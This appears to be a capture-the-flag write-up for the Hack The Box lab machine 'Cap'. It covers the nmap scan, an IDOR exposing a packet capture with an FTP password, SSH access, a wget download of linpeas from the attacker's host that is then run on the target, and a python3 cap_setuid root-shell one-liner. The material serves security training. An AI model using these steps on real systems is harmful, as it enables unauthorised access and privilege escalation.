---
title: "Hack The Box Machine - Cap - Easy - Linux"
date: 2026-12-14 09:50:15 +0700
categories: [ctf-event]
tags: [ctf-challenges, htb, lab]
render_with_liquid: false
---

Difficulty: Easy - Linux

nmap scan

```bash
┌──(x㉿x)-[~/htbMachine/retired/cap]
└─$ sudo nmap 10.129.66.120 -A -T4
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-06 03:31 EST
Nmap scan report for 10.129.66.120
Host is up (0.28s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 995/tcp)
HOP RTT       ADDRESS
1   708.68 ms 10.10.16.1
2   758.22 ms 10.129.66.120

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 23.64 seconds
```

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-86ee885885feaf7f02de1bd47be0a67f.png)

Access the web

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-b9cb041e24b61aa2aa3e391e0c4aa87f.png)

Access security snapshot tab

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-32671dd0152b623e8cb8511a963fcb82.png)

Change id to 0 to get another user data.

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-ddec7ba35d6ac6685ed24e1eb5ad5503.png)

Inspect the pcap and follow the ftp/tcp stream that contains the credential.

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-858cb6b877bccdd8d2681353ff10e49e.png)

```text
220 (vsFTPd 3.0.3)



USER nathan



331 Please specify the password.



PASS Buck3tH4TF0RM3!



230 Login successful.



SYST



215 UNIX Type: L8



PORT 192,168,196,1,212,140



200 PORT command successful. Consider using PASV.



LIST



150 Here comes the directory listing.

226 Directory send OK.



PORT 192,168,196,1,212,141



200 PORT command successful. Consider using PASV.



LIST -al



150 Here comes the directory listing.

226 Directory send OK.



TYPE I



200 Switching to Binary mode.



PORT 192,168,196,1,212,143



200 PORT command successful. Consider using PASV.



RETR notes.txt



550 Failed to open file.



QUIT



221 Goodbye.
```

Access to ftp server and get user flag

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-d3208dfe909414df00f6343b090d83fc.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/retired/cap]
└─$ ftp nathan@10.129.66.120
Connected to 10.129.66.120.
220 (vsFTPd 3.0.3)
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> list
?Invalid command.
ftp> ?
Commands may be abbreviated.  Commands are:

!		edit		lpage		nlist		rcvbuf		struct
$		epsv		lpwd		nmap		recv		sunique
account		epsv4		ls		ntrans		reget		system
append		epsv6		macdef		open		remopts		tenex
ascii		exit		mdelete		page		rename		throttle
bell		features	mdir		passive		reset		trace
binary		fget		mget		pdir		restart		type
bye		form		mkdir		pls		rhelp		umask
case		ftp		mls		pmlsd		rmdir		unset
cd		gate		mlsd		preserve	rstatus		usage
cdup		get		mlst		progress	runique		user
chmod		glob		mode		prompt		send		verbose
close		hash		modtime		proxy		sendport	xferbuf
cr		help		more		put		set		?
debug		idle		mput		pwd		site
delete		image		mreget		quit		size
dir		lcd		msend		quote		sndbuf
disconnect	less		newer		rate		status
ftp> ls
229 Entering Extended Passive Mode (|||45490|)
150 Here comes the directory listing.
-r--------    1 1001     1001           33 Nov 06 08:21 user.txt
226 Directory send OK.
ftp> more user.txt
6fa1ca657110b175df1a9ed15758de0e
ftp>
```

Using gleaned credential to remote access, execute the linepeas to get information and ready to privesc

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-2217730d0c36cb9e8de19f4f11642d70.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/retired/cap]
└─$ ssh nathan@10.129.66.120
The authenticity of host '10.129.66.120 (10.129.66.120)' can't be established.
ED25519 key fingerprint is SHA256:UDhIJpylePItP3qjtVVU+GnSyAZSr+mZKHzRoKcmLUI.
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:63: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.66.120' (ED25519) to the list of known hosts.
nathan@10.129.66.120's password:
Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-80-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Fri Nov  6 08:47:37 UTC 2026

  System load:           0.0
  Usage of /:            36.7% of 8.73GB
  Memory usage:          21%
  Swap usage:            0%
  Processes:             223
  Users logged in:       0
  IPv4 address for eth0: 10.129.66.120
  IPv6 address for eth0: dead:beef::250:56ff:feb9:315f

 * Super-optimized for small spaces - read how we shrank the memory
   footprint of MicroK8s to make it the smallest full K8s around.

   https://ubuntu.com/blog/microk8s-memory-optimisation

63 updates can be applied immediately.
42 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

Last login: Thu May 27 11:21:27 2021 from 10.10.14.7
nathan@cap:~$ wget http://10.10.17.220:8881/linpeas.sh
--2026-11-06 08:50:28--  http://10.10.17.220:8881/linpeas.sh
Connecting to 10.10.17.220:8881... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1822417 (1.7M) [text/x-sh]
Saving to: ‘linpeas.sh’

linpeas.sh                100%[=====================================>]   1.74M   618KB/s    in 2.9s

2026-11-06 08:50:31 (618 KB/s) - ‘linpeas.sh’ saved [1822417/1822417]

nathan@cap:~$ ls
linpeas.sh  user.txt
nathan@cap:~$ chmod +x linpeas.sh
nathan@cap:~$ ./linpeas.sh > result.txt
. . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . ./linpeas.sh: 12163: local: ;: bad variable name
./linpeas.sh: 12531: local: /lib/apparmor/apparmor: bad variable name
./linpeas.sh: 12531: local: /sbin/iscsid: bad variable name
./linpeas.sh: 12531: local: /usr/bin/grub-editenv: bad variable name
./linpeas.sh: 12974: local: /run/dmeventd-client: bad variable name
Sorry, try again.
nathan@cap:~$
```

Find the file has special capabilities that can be abused to obtain root privileges.

![](/assets/img/hack-the-box-machine-cap-easy-linux/hack-the-box-machine-cap-easy-linux-5becaa96d8061d3da1676c2f1c36fb7c.png)

```text
══╣ Processes with capability sets (non-zero CapEff/CapAmb, limit 40) (T1548.001)
Files with capabilities (limited to 50):
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

Privesc and get flag

```bash
nathan@cap:~$ python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@cap:~# cat /root/root.txt
a7c5571709615ca069882f7f6b68c9b8
root@cap:~#
```
